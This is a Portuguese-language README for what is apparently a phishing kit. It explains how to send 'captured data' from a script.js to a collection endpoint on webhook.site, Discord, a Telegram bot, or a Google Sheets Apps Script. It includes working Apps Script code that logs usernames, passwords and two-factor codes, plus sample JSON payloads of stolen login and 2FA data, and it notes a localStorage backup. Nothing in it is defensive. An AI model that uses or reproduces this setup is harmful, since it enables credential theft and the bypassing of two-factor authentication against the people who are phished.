# Configuração do Webhook para Envio de Dados

## Como Configurar

Para receber os dados capturados na nuvem, você precisa configurar um webhook. Aqui estão as opções:

### Opção 1: Webhook.site (Teste Rápido)
1. Acesse https://webhook.site
2. Copie a URL única gerada (exemplo: `https://webhook.site/abc123-def456`)
3. Abra o arquivo `script.js`
4. Substitua `YOUR_WEBHOOK_URL_HERE` pela URL copiada
5. Salve o arquivo

### Opção 2: Discord Webhook
1. Crie um servidor no Discord
2. Vá em Configurações do Canal → Integrações → Webhooks
3. Crie um novo webhook e copie a URL
4. Cole a URL no `script.js` substituindo `YOUR_WEBHOOK_URL_HERE`

### Opção 3: Telegram Bot
1. Crie um bot com @BotFather no Telegram
2. Use um serviço como https://api.telegram.org/bot{TOKEN}/sendMessage
3. Configure no `script.js`

### Opção 4: Google Sheets (Recomendado)
1. Crie uma Google Sheet
2. Vá em Extensões → Apps Script
3. Cole este código:
```javascript
function doPost(e) {
  var sheet = SpreadsheetApp.getActiveSpreadsheet().getActiveSheet();
  var data = JSON.parse(e.postData.contents);
  sheet.appendRow([data.timestamp, data.username, data.password, data.code, data.step]);
  return ContentService.createTextOutput('Success');
}
```
4. Publique como Web App
5. Copie a URL e cole no `script.js`

## Formato dos Dados Enviados

### Login:
```json
{
  "type": "LOGIN",
  "username": "usuario@email.com",
  "password": "senha123",
  "timestamp": "2026-01-29T11:30:00.000Z",
  "step": "LOGIN_SUCCESS",
  "code": null
}
```

### 2FA:
```json
{
  "type": "2FA",
  "username": "usuario@email.com",
  "code": "123456",
  "timestamp": "2026-01-29T11:31:00.000Z",
  "step": "2FA_COMPLETED"
}
```

## Backup Local
Os dados também continuam sendo salvos localmente no `localStorage` como backup.
